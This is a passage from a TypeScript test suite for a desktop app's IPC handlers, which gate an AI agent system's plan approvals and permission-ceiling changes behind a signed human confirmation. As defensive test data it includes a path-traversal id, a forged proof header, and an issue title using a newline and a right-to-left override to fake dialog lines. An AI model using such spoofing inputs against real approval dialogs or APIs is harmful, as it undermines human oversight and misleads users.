		if (pathname.startsWith("/api/v1/lado/executions/")) {
			if (init.method === "GET") return routes.execution ? routes.execution() : json(200, executionResponse());
			if (typeof init.body === "string" && JSON.parse(init.body).dryRun === true) {
				return routes.integrationPreview ? routes.integrationPreview() : json(200, integrationPreview());
			}
			return routes.integration ? routes.integration() : json(200, integrationApproved);
		}
		if (init.method === "GET" && pathname.startsWith("/api/v1/lado/tasks/")) {
			return routes.task ? routes.task() : json(200, taskView());
		}
		if (init.method === "GET" && pathname.startsWith("/api/v1/lado/plans/")) {
			return routes.plan ? routes.plan() : json(200, planResponse());
		}
		if (init.method === "GET" && pathname === "/api/v1/lado/effective") {
			return routes.effective ? routes.effective() : json(200, effectiveResponse());
		}
		if (init.method === "GET" && pathname.startsWith("/api/v1/lado/projects/")) {
			return routes.settings ? routes.settings() : json(200, settingsResponse());
		}
		if (init.method === "GET" && pathname.startsWith("/api/v1/projects/")) {
			return routes.project ? routes.project() : json(200, projectResponse());
		}
		if (init.method === "PUT") return routes.put ? routes.put() : json(200, settingsResponse(false));
		if (init.method === "GET") return routes.rule ? routes.rule() : json(200, { rule: ceilingRule(), versions: [] });
		if (init.method === "PATCH") {
			return routes.patch ? routes.patch() : json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: changedCeiling });
		}
		return routes.approve ? routes.approve() : json(200, approval);
	});
	const dialog = { showMessageBox: vi.fn(async (..._args: unknown[]) => ({ response: 1, checkboxChecked: false })) };
	registerLadoPresenceIpc({
		ipcMain: { handle: (channel: string, handler: Handler) => handlers.set(channel, handler) } as unknown as LadoPresenceDeps["ipcMain"],
		dialog: dialog as unknown as LadoPresenceDeps["dialog"],
		fetch,
		token: () => "desktop-token",
		daemonBaseUrl: () => BASE,
		parentWindow: () => window,
		locale: () => "en",
		isTrustedSender: (sender) => sender === shell,
		// With these, every proof has NONCE and EXPIRES, the pinned vector's.
		now: () => 1_792_399_940_000,
		randomBytes: (size) => new Uint8Array(size),
		...overrides,
	});
	const approveHandler = handlers.get(LADO_PRESENCE_APPROVE_PLAN_CHANNEL);
	const changeRuleHandler = handlers.get(LADO_PRESENCE_CHANGE_RULE_CHANNEL);
	const setModeHandler = handlers.get(LADO_PRESENCE_SET_LADO_MODE_CHANNEL);
	const adoptSetupHandler = handlers.get(LADO_PRESENCE_ADOPT_SETUP_CHANNEL);
	const restoreSetupHandler = handlers.get(LADO_PRESENCE_RESTORE_SETUP_CHANNEL);
	const changeSetupHandler = handlers.get(LADO_PRESENCE_CHANGE_SETUP_CHANNEL);
	const integrationHandler = handlers.get(LADO_PRESENCE_APPROVE_INTEGRATION_CHANNEL);
	const checksHandler = handlers.get(LADO_PRESENCE_CHANGE_PROJECT_CHECKS_CHANNEL);
	const browserRolesHandler = handlers.get(LADO_PRESENCE_CHANGE_BROWSER_ROLES_CHANNEL);
	const chromeHandler = handlers.get(LADO_PRESENCE_CHANGE_CLAUDE_CHROME_CHANNEL);
	const dbChangesHandler = handlers.get(LADO_PRESENCE_CHANGE_DB_CHANGES_CHANNEL);
	const dbApplyHandler = handlers.get(LADO_PRESENCE_APPLY_DB_CHANGES_CHANNEL);
	const allowancesHandler = handlers.get(LADO_PRESENCE_CHANGE_AUTOMATION_ALLOWANCES_CHANNEL);
	const accessHandler = handlers.get(LADO_PRESENCE_CHANGE_AUTOMATION_ACCESS_CHANNEL);
	const acceptCompletionHandler = handlers.get(LADO_PRESENCE_ACCEPT_COMPLETION_CHANNEL);
	const completionSettingsHandler = handlers.get(LADO_PRESENCE_CHANGE_COMPLETION_SETTINGS_CHANNEL);
	const routineSettingsHandler = handlers.get(LADO_PRESENCE_CHANGE_ROUTINE_SETTINGS_CHANNEL);
	const connectorAccessHandler = handlers.get(LADO_PRESENCE_CHANGE_CONNECTOR_ACCESS_CHANNEL);
	const slackDraftHandler = handlers.get(LADO_PRESENCE_APPROVE_SLACK_DRAFT_CHANNEL);
	const sendPermitHandler = handlers.get(LADO_PRESENCE_APPROVE_SEND_PERMIT_CHANNEL);
	if (
		!approveHandler ||
		!changeRuleHandler ||
		!setModeHandler ||
		!adoptSetupHandler ||
		!restoreSetupHandler ||
		!changeSetupHandler ||
		!integrationHandler ||
		!checksHandler ||
		!browserRolesHandler ||
		!chromeHandler ||
		!dbChangesHandler ||
		!dbApplyHandler ||
		!allowancesHandler ||
		!accessHandler ||
		!acceptCompletionHandler ||
		!completionSettingsHandler ||
		!routineSettingsHandler ||
		!connectorAccessHandler ||
		!slackDraftHandler ||
		!sendPermitHandler
	) {
		throw new Error("a presence channel is not registered");
	}
	return {
		approve: (input: unknown, sender: unknown = shell) =>
			approveHandler({ sender }, input) as Promise<LadoPresenceApproveResult>,
		changeRule: (input: unknown, sender: unknown = shell) =>
			changeRuleHandler({ sender }, input) as Promise<LadoPresenceRuleChangeResult>,
		setMode: (input: unknown, sender: unknown = shell) =>
			setModeHandler({ sender }, input) as Promise<LadoPresenceModeResult>,
		adoptSetup: (input: unknown, sender: unknown = shell) =>
			adoptSetupHandler({ sender }, input) as Promise<LadoPresenceAdoptSetupResult>,
		restoreSetup: (input: unknown, sender: unknown = shell) =>
			restoreSetupHandler({ sender }, input) as Promise<LadoPresenceRestoreSetupResult>,
		changeSetup: (input: unknown, sender: unknown = shell) =>
			changeSetupHandler({ sender }, input) as Promise<LadoPresenceSetupChangeResult>,
		approveIntegration: (input: unknown, sender: unknown = shell) =>
			integrationHandler({ sender }, input) as Promise<LadoPresenceIntegrationResult>,
		changeChecks: (input: unknown, sender: unknown = shell) =>
			checksHandler({ sender }, input) as Promise<LadoPresenceChecksResult>,
		changeBrowserRoles: (input: unknown, sender: unknown = shell) =>
			browserRolesHandler({ sender }, input) as Promise<LadoPresenceBrowserRolesResult>,
		changeChrome: (input: unknown, sender: unknown = shell) =>
			chromeHandler({ sender }, input) as Promise<LadoPresenceClaudeChromeResult>,
		changeDbChanges: (input: unknown, sender: unknown = shell) =>
			dbChangesHandler({ sender }, input) as Promise<LadoPresenceDbChangesResult>,
		applyDbChanges: (input: unknown, sender: unknown = shell) =>
			dbApplyHandler({ sender }, input) as Promise<LadoPresenceApplyDbChangesResult>,
		changeAllowances: (input: unknown, sender: unknown = shell) =>
			allowancesHandler({ sender }, input) as Promise<LadoPresenceAutomationAllowancesResult>,
		changeAccess: (input: unknown, sender: unknown = shell) =>
			accessHandler({ sender }, input) as Promise<LadoPresenceAutomationAccessResult>,
		acceptCompletion: (input: unknown, sender: unknown = shell) =>
			acceptCompletionHandler({ sender }, input) as Promise<LadoPresenceAcceptCompletionResult>,
		changeCompletionSettings: (input: unknown, sender: unknown = shell) =>
			completionSettingsHandler({ sender }, input) as Promise<LadoPresenceCompletionSettingsResult>,
		changeRoutineSettings: (input: unknown, sender: unknown = shell) =>
			routineSettingsHandler({ sender }, input) as Promise<LadoPresenceRoutineSettingsResult>,
		changeConnectorAccess: (input: unknown, sender: unknown = shell) =>
			connectorAccessHandler({ sender }, input) as Promise<LadoPresenceConnectorAccessResult>,
		approveSlackDraft: (input: unknown, sender: unknown = shell) =>
			slackDraftHandler({ sender }, input) as Promise<LadoPresenceSlackDraftResult>,
		approveSendPermit: (input: unknown, sender: unknown = shell) =>
			sendPermitHandler({ sender }, input) as Promise<LadoPresenceSendPermitResult>,
		calls,
		dialog,
		fetch,
		window,
	};
}

function expectSigned(call: { url: string; init: RequestInit }, method: string, body: string) {
	const headers = call.init.headers as Record<string, string>;
	expect(call.init.method).toBe(method);
	expect(call.init.body).toBe(body);
	// The proof covers exactly the path and the bytes that were sent.
	expect(headers).toEqual({
		"content-type": "application/json",
		[LADO_PRESENCE_HEADER]: signLadoPresence(ladoPresenceKey("desktop-token"), method, new URL(call.url).pathname, body, NONCE, EXPIRES),
	});
}

// A request main sends without a proof: a preview, or a change that needs none.
function expectUnsigned(call: { url: string; init: RequestInit }, method: string, body: string) {
	expect(call.init.method).toBe(method);
	expect(call.init.body).toBe(body);
	expect(call.init.headers).toEqual({ "content-type": "application/json" });
}

function dialogOptions(dialog: ReturnType<typeof setup>["dialog"]): MessageBoxOptions {
	const args = dialog.showMessageBox.mock.lastCall ?? [];
	return args[args.length - 1] as MessageBoxOptions;
}

describe("signLadoPresence", () => {
	it("derives the key and signs the vector the daemon pins", () => {
		const key = ladoPresenceKey("desktop-token");
		expect(key).toHaveLength(32);
		expect(
			signLadoPresence(key, "POST", "/api/v1/lado/plans/lado-plan-1/approve", VECTOR_BODY, "AAAAAAAAAAAAAAAAAAAAAA", 1792400000),
		).toBe(VECTOR);
	});
});

describe("registerLadoPresenceIpc", () => {
	it("refuses a caller that is not the app's shell", async () => {
		const { approve, dialog, fetch } = setup();
		await expect(approve({ revisionId: "lado-plan-1" }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it.each([
		null,
		"lado-plan-1",
		{},
		{ revisionId: 7 },
		{ revisionId: "" },
		{ revisionId: "../lado-plan-1" },
		{ revisionId: "lado plan" },
		{ revisionId: "x".repeat(129) },
	])("refuses the revision id in %j", async (input) => {
		const { approve, fetch } = setup();
		await expect(approve(input)).resolves.toMatchObject({ status: "error", code: "LADO_PLAN_REVISION_ID_INVALID" });
		expect(fetch).not.toHaveBeenCalled();
	});

	it("reports a daemon that is not ready", async () => {
		const { approve, dialog, fetch } = setup({ daemonBaseUrl: () => null });
		await expect(approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({
			status: "error",
			code: "SERVICE_UNAVAILABLE",
		});
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("sends nothing when the human cancels", async () => {
		const { approve, calls, dialog, window } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });

		await expect(approve({ revisionId: "lado-plan-1" })).resolves.toEqual({ status: "cancelled" });

		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}/api/v1/lado/plans/lado-plan-1`],
			["GET", `${BASE}/api/v1/lado/effective?taskId=lado-task-1`],
		]);
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				buttons: ["Cancel", "Approve"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
	});

	it("signs the plan and rule snapshot hashes together", async () => {
		const { approve, calls } = setup();
		// The renderer cannot pick either hash or add headers.
		const result = await approve({
			revisionId: "lado-plan-1",
			sha256: "f".repeat(64),
			policySha256: "e".repeat(64),
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "approved", approval });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}/api/v1/lado/plans/lado-plan-1`],
			["GET", `${BASE}/api/v1/lado/effective?taskId=lado-task-1`],
			["POST", `${BASE}/api/v1/lado/plans/lado-plan-1/approve`],
		]);
		expectSigned(calls[2]!, "POST", `{"sha256":"${SHA}","policySha256":"${POLICY_SHA}"}`);
	});

	it("refuses to approve when the effective rules cannot be read", async () => {
		const unreadable: [string, Route, string | undefined][] = [
			[
				"an error envelope",
				() => json(409, { error: "conflict", code: "LADO_PLAN_BLOB_MISSING", message: "The pinned copy of this plan is missing." }),
				"LADO_PLAN_BLOB_MISSING",
			],
			["a broken answer", () => new Response("bad gateway", { status: 502 }), undefined],
			["no snapshot hash", () => json(200, effectiveResponse({ snapshotSha256: "" })), UNREADABLE],
			["a short snapshot hash", () => json(200, effectiveResponse({ snapshotSha256: "c".repeat(63) })), UNREADABLE],
			["another task's rules", () => json(200, effectiveResponse({ taskId: "lado-task-2" })), UNREADABLE],
			["no rules", () => json(200, { ...effectiveResponse(), rules: undefined }), UNREADABLE],
			["an unreachable daemon", () => Promise.reject(new TypeError("fetch failed")), "SERVICE_UNAVAILABLE"],
		];
		for (const [name, effective, code] of unreadable) {
			const { approve, calls, dialog } = setup({}, { effective });
			const result = await approve({ revisionId: "lado-plan-1" });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			// No confirmation is shown and nothing is sent.
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET", "GET"]);
		}
	});

	it("names the rules and their blocking problems in the confirmation", async () => {
		const blocked = effectiveResponse({
			permissionCeiling: "bypass-permissions",
			problems: [
				{ code: "LADO_AGENT_NOT_CHOSEN", severity: "blocking", rules: [], details: {} },
				{ code: "LADO_RULES_CONFLICT", severity: "blocking", rules: ["a", "b"], details: {} },
				{ code: "LADO_CODEX_ASKS_APPROVAL", severity: "info", rules: [], details: { mode: "auto" } },
			],
		});
		const { approve, dialog } = setup({}, { effective: () => json(200, blocked) });
		await approve({ revisionId: "lado-plan-1" });
		expect(dialogOptions(dialog).detail?.split("\n\n").slice(-1)).toEqual([
			"Rules: 2 on, permission ceiling Bypass permissions\nrules sha256 cccccccccccc\n" +
				"Blocking problems: 2. The task stays blocked until they are fixed.",
		]);
	});

	it.each([
		["LADO_PLAN_INVALID", { valid: false }],
		["LADO_PLAN_SUPERSEDED", { latest: false }],
	] as const)("does not ask about a plan the daemon would refuse (%s)", async (code, overrides) => {
		const { approve, calls, dialog } = setup({}, { plan: () => json(200, planResponse(overrides)) });
		await expect(approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({ status: "error", code });
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls).toHaveLength(1);
	});

	it("returns the daemon's error envelope", async () => {
		const missing = setup({}, {
			plan: () => json(404, { error: "not_found", code: "LADO_PLAN_NOT_FOUND", message: "Unknown plan revision", requestId: "req-1" }),
		});
		await expect(missing.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			code: "LADO_PLAN_NOT_FOUND",
			message: "Unknown plan revision",
		});
		expect(missing.dialog.showMessageBox).not.toHaveBeenCalled();

		const refused = setup({}, {
			approve: () =>
				json(403, {
					error: "forbidden",
					code: "LADO_PRESENCE_EXPIRED",
					message: "The confirmation expired. Approve again in the AO desktop app.",
					details: { revisionId: "lado-plan-1" },
				}),
		});
		await expect(refused.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_EXPIRED",
			message: "The confirmation expired. Approve again in the AO desktop app.",
			details: { revisionId: "lado-plan-1" },
		});

		const broken = setup({}, { approve: () => new Response("bad gateway", { status: 502 }) });
		await expect(broken.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			message: "The AO daemon answered HTTP 502.",
		});
	});

	it("turns failures into results instead of throwing across IPC", async () => {
		const down = setup({}, { plan: () => Promise.reject(new TypeError("fetch failed")) });
		await expect(down.approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({
			status: "error",
			code: "SERVICE_UNAVAILABLE",
		});
		expect(down.dialog.showMessageBox).not.toHaveBeenCalled();

		const lost = setup({}, { approve: () => Promise.reject(new TypeError("fetch failed")) });
		await expect(lost.approve({ revisionId: "lado-plan-1" })).resolves.toMatchObject({
			status: "error",
			code: "SERVICE_UNAVAILABLE",
		});

		const noDialog = setup();
		noDialog.dialog.showMessageBox.mockRejectedValueOnce(new Error("window is gone"));
		await expect(noDialog.approve({ revisionId: "lado-plan-1" })).resolves.toEqual({
			status: "error",
			message: "window is gone",
		});
		expect(noDialog.calls).toHaveLength(2);
	});

	it("words the confirmation from main's catalog in the current language", async () => {
		let locale: AppLocale = "ko";
		const { approve, dialog } = setup({ locale: () => locale, parentWindow: () => null });

		await approve({ revisionId: "lado-plan-1" });
		const ko = trayCatalogs.ko;
		// No window to attach to: the dialog gets the options alone.
		expect(dialog.showMessageBox.mock.lastCall).toHaveLength(1);
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.approveTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.approve"]],
			detail: [
				ko["lado.presence.approveDetail"]
					.replace("{{task}}", "Fix the flaky login test")
					.replace("{{issue}}", "github:acme/demo#12")
					.replace("{{revision}}", "3")
					.replace("{{sha}}", "aaaaaaaaaaaa"),
				ko["lado.presence.approveRules"]
					.replace("{{on}}", "2")
					.replace("{{ceiling}}", ko["lado.presence.mode.auto"])
					.replace("{{sha}}", "cccccccccccc"),
			].join("\n\n"),
		});
		expect(dialogOptions(dialog).message).not.toBe(trayCatalogs.en["lado.presence.approveTitle"]);

		// A language change applies to the next confirmation.
		locale = "en";
		await approve({ revisionId: "lado-plan-1" });
		expect(dialogOptions(dialog)).toMatchObject({
			message: "Approve this plan?",
			detail:
				"Fix the flaky login test\ngithub:acme/demo#12, revision 3\nsha256 aaaaaaaaaaaa\n\n" +
				"LADO starts work only from the plan you approve.\n\n" +
				"Rules: 2 on, permission ceiling Auto\nrules sha256 cccccccccccc",
		});
	});

	it("keeps an issue title from faking the dialog's other lines", async () => {
		const title = "Fix login\ngithub:acme/other#1, revision 9\u202e";
		const { approve, dialog } = setup({}, { plan: () => json(200, planResponse({ title })) });
		await approve({ revisionId: "lado-plan-1" });
		expect(dialogOptions(dialog).detail?.split("\n").slice(0, 3)).toEqual([
			"Fix login github:acme/other#1, revision 9",
			"github:acme/demo#12, revision 3",
			"sha256 aaaaaaaaaaaa",
		]);
	});
});

describe("approving while accepting the issue's changes (#134)", () => {
	const request = { revisionId: "lado-plan-1", acceptIssueChanges: true, expectedIssueSnapshotSha256: ISSUE_SHA };

	it("names what changed, then signs the issue hash main read from the daemon", async () => {
		const { approve, calls, dialog } = setup();
		// The renderer cannot pick the accepted hash or any other hash.
		const result = await approve({
			...request,
			acceptIssueSnapshotSha256: "f".repeat(64),
			issueSnapshotSha256: "f".repeat(64),
			sha256: "e".repeat(64),
		});

		expect(result).toEqual({ status: "approved", approval });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}/api/v1/lado/plans/lado-plan-1`],
			["GET", `${BASE}/api/v1/lado/effective?taskId=lado-task-1`],
			["GET", `${BASE}/api/v1/lado/tasks/lado-task-1`],
			["POST", `${BASE}/api/v1/lado/plans/lado-plan-1/approve`],
		]);
		expectSigned(
			calls[3]!,
			"POST",
			`{"sha256":"${SHA}","policySha256":"${POLICY_SHA}","acceptIssueSnapshotSha256":"${ISSUE_SHA}"}`,
		);
		expect(dialogOptions(dialog)).toMatchObject({
			message: "Approve this plan?",
			buttons: ["Cancel", "Ignore changes and approve"],
			detail:
				"Fix the flaky login test\ngithub:acme/demo#12, revision 3\nsha256 aaaaaaaaaaaa\n\n" +
				"LADO starts work only from the plan you approve.\n\n" +
				"The issue changed after this plan was made:\nBody changed\nComments: 2 added, 1 edited, 0 removed\n" +
				"issue sha256 999999999999\n\n" +
				"Approving records that these changes do not affect the plan. If the issue changes again, the approval is blocked again.\n\n" +
				"Rules: 2 on, permission ceiling Auto\nrules sha256 cccccccccccc",
		});
	});

	it("refuses an issue that changed after the developer reviewed it, before asking", async () => {
		// The task view showed the developer the issue as hash 8…; it reads as 9… now.
		const { approve, calls, dialog } = setup();
		await expect(approve({ ...request, expectedIssueSnapshotSha256: "8".repeat(64) })).resolves.toMatchObject({
			status: "error",
			code: "LADO_ISSUE_CHANGED_AGAIN",
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "GET", "GET"]);
	});

	it("refuses to accept changes without the issue the developer reviewed", async () => {
		for (const expected of [undefined, "", "9".repeat(63), "F".repeat(64), 42]) {
			const { approve, calls, dialog } = setup();
			await expect(approve({ ...request, expectedIssueSnapshotSha256: expected })).resolves.toMatchObject({
				status: "error",
				code: "LADO_ISSUE_SNAPSHOT_SHA_INVALID",
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls).toHaveLength(0);
		}
	});

	it("approves as usual when the issue did not change", async () => {
		const { approve, calls, dialog } = setup({}, { task: () => json(200, taskView({ issueChangedSincePlan: false, issueChanges: undefined })) });
		await expect(approve(request)).resolves.toEqual({ status: "approved", approval });
		expect(dialogOptions(dialog).buttons).toEqual(["Cancel", "Approve"]);
		expect(dialogOptions(dialog).detail).not.toContain("The issue changed");
		expect(calls).toHaveLength(4);
		expectSigned(calls[3]!, "POST", `{"sha256":"${SHA}","policySha256":"${POLICY_SHA}"}`);
	});

	it("refuses when the issue changed but the daemon could not read it", async () => {
		const { approve, calls, dialog } = setup({}, {
			task: () => json(200, taskView({ issueSnapshotSha256: undefined, issueChanges: undefined, issueReadError: "rate limited" })),
		});
		await expect(approve(request)).resolves.toMatchObject({ status: "error", code: "LADO_ISSUE_READ_FAILED" });
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "GET", "GET"]);
	});

	it("does not ask when the task view cannot be read", async () => {
		const unreadable: [string, Route, string | undefined][] = [
			["another task", () => json(200, taskView({ task: { ...planResponse().task, id: "lado-task-2" } })), UNREADABLE],
			["no change flag", () => json(200, taskView({ issueChangedSincePlan: undefined })), UNREADABLE],
			["a short issue hash", () => json(200, taskView({ issueSnapshotSha256: "9".repeat(63) })), UNREADABLE],
			[
				"an error envelope",
				() => json(404, { error: "not_found", code: "LADO_TASK_NOT_FOUND", message: "Unknown task" }),
				"LADO_TASK_NOT_FOUND",
			],
		];
		for (const [name, task, code] of unreadable) {
			const { approve, calls, dialog } = setup({}, { task });
			const result = await approve(request);
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET", "GET", "GET"]);
		}
	});

	it("names a change the daemon does not describe by the hash alone", async () => {
		const { approve, dialog } = setup({}, { task: () => json(200, taskView({ issueChanges: undefined })) });
		await approve(request);
		expect(dialogOptions(dialog).detail).toContain("The issue changed after this plan was made:\n—\nissue sha256 999999999999");
	});

	it("words the confirmation in Russian without plural keys", async () => {
		const { approve, dialog } = setup({ locale: () => "ru" });
		await approve(request);
		const ru = trayCatalogs.ru;
		const changes = [
			ru["lado.presence.issueChanges.body"],
			ru["lado.presence.issueChanges.comments"].replace("{{added}}", "2").replace("{{edited}}", "1").replace("{{removed}}", "0"),
		].join("\n");
		expect(dialogOptions(dialog).buttons).toEqual([ru["lado.presence.cancel"], ru["lado.presence.approveIgnoring"]]);
		expect(dialogOptions(dialog).detail?.split("\n\n").slice(2, 4).join("\n\n")).toBe(
			ru["lado.presence.ignoreIssueChanges"].replace("{{changes}}", changes).replace("{{sha}}", "999999999999"),
		);
		expect(dialogOptions(dialog).detail).toContain("Комментарии: добавлено 2, изменено 1, удалено 0");
		expect(dialogOptions(dialog).detail).not.toMatch(/\{\{|\}\}/);
	});
});

describe("the permission ceiling change", () => {
	const request = { ruleId: CEILING, ceiling: { mode: "bypass-permissions" } };
	const rulePath = `/api/v1/lado/rules/${CEILING}`;

	it("changes the permission ceiling after confirmation", async () => {
		const { changeRule, calls, dialog, window } = setup();
		// The renderer cannot pick the base version or add headers.
		const result = await changeRule({ ...request, baseVersion: 9, headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "changed", rule: changedCeiling });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Change a LADO rule?",
				detail:
					"Permission ceiling: Auto → Bypass permissions\n\nNo LADO run goes above this mode. " +
					"Tasks approved under the current rules need a new approval.",
				buttons: ["Cancel", "Change"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${rulePath}`],
			["PATCH", `${BASE}${rulePath}`],
		]);
		expectSigned(calls[1]!, "PATCH", `{"baseVersion":2,"ceiling":{"mode":"bypass-permissions"}}`);
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeRule(request)).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup();
		await expect(same.changeRule({ ruleId: CEILING, ceiling: { mode: "auto" } })).resolves.toEqual({
			status: "changed",
			rule: ceilingRule(),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses a rule change from an untrusted sender", async () => {
		const { changeRule, dialog, fetch } = setup();
		await expect(changeRule(request, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("refuses to change a rule that is not the permission ceiling", async () => {
		for (const input of [
			{ ruleId: "plan.approval.required", ceiling: { mode: "auto" } },
			{ ruleId: "team.rule", ceiling: { mode: "auto" } },
			{ ruleId: CEILING, ceiling: { mode: "default" } },
			{ ruleId: CEILING },
			{ ruleId: CEILING, mode: "auto" },
			null,
		]) {
			const { changeRule, dialog, fetch } = setup();
			await expect(changeRule(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_RULE_CEILING_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}

		// The daemon's answer decides, not the id the renderer sent.
		for (const answer of [ceilingRule({ protected: false }), ceilingRule({ id: "team.rule" })]) {
			const { changeRule, calls, dialog } = setup({}, { rule: () => json(200, { rule: answer, versions: [] }) });
			await expect(changeRule(request)).resolves.toMatchObject({ status: "error", code: "LADO_RULE_CEILING_INVALID" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("repairs a ceiling without a valid mode", async () => {
		const broken = ceilingRule({ ceiling: undefined });
		const { changeRule, calls, dialog } = setup({}, { rule: () => json(200, { rule: broken, versions: [] }) });
		await expect(changeRule(request)).resolves.toEqual({ status: "changed", rule: changedCeiling });
		expect(dialogOptions(dialog).detail?.split("\n")[0]).toBe("Permission ceiling: — → Bypass permissions");
		expectSigned(calls[1]!, "PATCH", `{"baseVersion":2,"ceiling":{"mode":"bypass-permissions"}}`);
	});

	it("returns the daemon's refusal of the change", async () => {
		const { changeRule } = setup({}, {
			patch: () =>
				json(409, {
					error: "conflict",
					code: "LADO_RULE_CHANGED",
					message: "The rule changed since you opened it.",
					details: { baseVersion: 2 },
				}),
		});
		await expect(changeRule(request)).resolves.toEqual({
			status: "error",
			code: "LADO_RULE_CHANGED",
			message: "The rule changed since you opened it.",
			details: { baseVersion: 2 },
		});
	});

	it("words the change from main's catalog in the current language", async () => {
		const { changeRule, dialog } = setup({ locale: () => "ko" });
		await changeRule(request);
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.ruleChangeTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.change"]],
			detail: ko["lado.presence.ceilingChangeDetail"]
				.replace("{{from}}", ko["lado.presence.mode.auto"])
				.replace("{{to}}", ko["lado.presence.mode.bypassPermissions"]),
		});
	});
});

// LADO fork: turning LADO mode off lets the project's workers start without
// an approved plan, so only the human may do it.
describe("changing a rule's operation mode (#124)", () => {
	const RULE = "git.commit.message.korean";
	const rulePath = `/api/v1/lado/rules/${RULE}`;
	// A rule with an operation mode, as LadoRuleResponse has it: unprotected,
	// a validator, and what it observed while observing.
	const operationRule = (overrides: Partial<LadoPresenceRule> & Record<string, unknown> = {}) =>
		({
			...ceilingRule({
				id: RULE,
				name: "Korean commit messages",
				category: "git",
				ceiling: undefined,
				enforcement: ["validator"],
				protected: false,
				strength: "detects",
				version: 4,
				versionId: "lado-rule-version-4",
			}),
			operation: "observe",
			observedRuns: 3,
			observedHeads: 7,
			...overrides,
		}) as LadoPresenceRule;
	const enforced = operationRule({ operation: "enforce", observedRuns: 0, observedHeads: 0, version: 5, versionId: "lado-rule-version-5" });
	const routes = (rule = operationRule()) => ({
		rule: () => json(200, { rule, versions: [] }),
		patch: () => json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: enforced }),
	});

	it("changes the mode after a confirmation naming the rule, what it observed and the new approval", async () => {
		const { changeRule, calls, dialog, window } = setup({}, routes());
		// The renderer cannot pick the base version, add headers or other edits.
		const result = await changeRule({
			ruleId: RULE,
			operation: { mode: "enforce" },
			baseVersion: 9,
			ceiling: { mode: "auto" },
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "changed", rule: enforced });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Change a LADO rule?",
				detail:
					"Rule: Korean commit messages\nOperation mode: Observe → Enforce\n\n" +
					"Observe only records what the rule would have blocked. Enforce blocks it.\n\n" +
					"Would have blocked while observing. Runs: 3 · heads: 7\n\n" +
					"Approved tasks this rule applies to, approval bundles included, need a new approval.",
				buttons: ["Cancel", "Change"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${rulePath}`],
			["PATCH", `${BASE}${rulePath}`],
		]);
		// The daemon checks the proof against exactly these bytes.
		expectSigned(calls[1]!, "PATCH", `{"baseVersion":4,"operation":{"mode":"enforce"}}`);
	});

	it("turns an enforcing rule back to observe the same way", async () => {
		const observing = operationRule({ operation: "observe", version: 6 });
		const { changeRule, calls, dialog } = setup({}, {
